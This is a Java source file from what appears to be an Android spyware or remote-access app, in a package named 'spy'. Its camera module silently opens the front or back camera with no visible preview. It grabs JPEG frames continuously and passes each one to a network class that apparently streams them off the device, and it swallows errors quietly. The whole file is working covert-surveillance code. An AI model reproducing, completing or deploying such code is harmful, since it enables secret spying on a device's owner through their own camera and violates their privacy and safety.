package com.spy;

import android.content.Context;
import android.graphics.ImageFormat;
import android.graphics.SurfaceTexture;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.hardware.camera2.params.StreamConfigurationMap;
import android.media.Image;
import android.media.ImageReader;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Range;
import android.util.Size;
import android.view.Surface;
import android.view.WindowManager;

import java.nio.ByteBuffer;
import java.util.Collections;

public final class Cam {

    private static final int[] ORIENT = {90, 0, 270, 180};

    private static CameraDevice dev;
    private static CameraCaptureSession ses;
    private static ImageReader reader;
    private static HandlerThread thread;
    private static Handler h;
    private static volatile boolean on;
    private static long last;
    private static int facing = CameraCharacteristics.LENS_FACING_FRONT;

    private Cam() {}

    static boolean on() { return on; }

    static void start(Context c) {
        if (on) return;
        on = true;
        Net.promoteCam();
        try {
            CameraManager m = (CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
            String id = pick(m);
            if (id == null) { on = false; Net.refresh(); return; }
            thread = new HandlerThread("spy-cam");
            thread.start();
            h = new Handler(thread.getLooper());
            reader = ImageReader.newInstance(Config.CAM_W, Config.CAM_H, ImageFormat.JPEG, 3);
            reader.setOnImageAvailableListener(Cam::frame, h);
            m.openCamera(id, new CameraDevice.StateCallback() {
                @Override public void onOpened(CameraDevice camera) { dev = camera; session(c); }
                @Override public void onDisconnected(CameraDevice camera) {
                    camera.close(); dev = null; on = false; Net.refresh();
                }
                @Override public void onError(CameraDevice camera, int e) {
                    camera.close(); dev = null; on = false; Net.refresh();
                }
            }, h);
        } catch (Exception e) { on = false; Net.refresh(); }
    }

    static void flip(Context c) {
        facing = facing == CameraCharacteristics.LENS_FACING_FRONT
                ? CameraCharacteristics.LENS_FACING_BACK
                : CameraCharacteristics.LENS_FACING_FRONT;
        on = false;
        try { if (ses != null) ses.close(); } catch (Exception ignored) {}
        try { if (dev != null) dev.close(); } catch (Exception ignored) {}
        try { if (reader != null) reader.close(); } catch (Exception ignored) {}
        try { if (thread != null) thread.quitSafely(); } catch (Exception ignored) {}
        ses = null; dev = null; reader = null; thread = null; h = null;
        start(c);
    }

    private static String pick(CameraManager m) {
        try {
            for (String id : m.getCameraIdList()) {
                CameraCharacteristics ch = m.getCameraCharacteristics(id);
                Integer f = ch.get(CameraCharacteristics.LENS_FACING);
                if (f != null && f == facing) return id;
            }
            String[] all = m.getCameraIdList();
            return all.length > 0 ? all[0] : null;
        } catch (Exception e) { return null; }
    }

    private static int rotation(Context c) {
        try {
            int r = ((WindowManager) c.getSystemService(Context.WINDOW_SERVICE))
                    .getDefaultDisplay().getRotation();
            return ORIENT[Math.max(0, Math.min(3, r))];
        } catch (Exception e) { return 90; }
    }

    private static void session(Context c) {
        try {
            dev.createCaptureSession(Collections.singletonList(reader.getSurface()),
                    new CameraCaptureSession.StateCallback() {
                        @Override public void onConfigured(CameraCaptureSession s) {
                            ses = s;
                            try {
                                CaptureRequest.Builder b =
                                        dev.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                                b.addTarget(reader.getSurface());
                                b.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                                b.set(CaptureRequest.JPEG_QUALITY, (byte) Config.CAM_JPEG);
                                b.set(CaptureRequest.JPEG_ORIENTATION, rotation(c));
                                b.set(CaptureRequest.CONTROL_AE_TARGET_FPS_RANGE,
                                        new Range<>(Config.CAM_FPS_MIN, Config.CAM_FPS_MAX));
                                b.set(CaptureRequest.CONTROL_AF_MODE,
                                        CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE);
                                s.setRepeatingRequest(b.build(), null, h);
                            } catch (Exception ignored) {}
                        }
                        @Override public void onConfigureFailed(CameraCaptureSession s) {
                            on = false; Net.refresh();
                        }
                    }, h);
        } catch (Exception ignored) {}
    }

    private static void frame(ImageReader r) {
        Image img = null;
        try {
            img = r.acquireLatestImage();
            if (img == null || !on) return;
            long now = System.currentTimeMillis();
            int gap = Math.max(30, 1000 / Math.max(1, Config.CAM_FPS_MAX));
            if (now - last < gap) return;
            last = now;
            ByteBuffer buf = img.getPlanes()[0].getBuffer();
            byte[] out = new byte[buf.remaining()];
            buf.get(out);
            Net.fast(Net.CAM, out);
        } catch (Exception ignored) {
        } finally {
            if (img != null) try { img.close(); } catch (Exception ignored) {}
        }
    }

    static void stop() {
        on = false;
        try { if (ses != null) ses.close(); } catch (Exception ignored) {}
        try { if (dev != null) dev.close(); } catch (Exception ignored) {}
        try { if (reader != null) reader.close(); } catch (Exception ignored) {}
        try { if (thread != null) thread.quitSafely(); } catch (Exception ignored) {}
        ses = null; dev = null; reader = null; thread = null; h = null;
        Net.refresh();
    }
}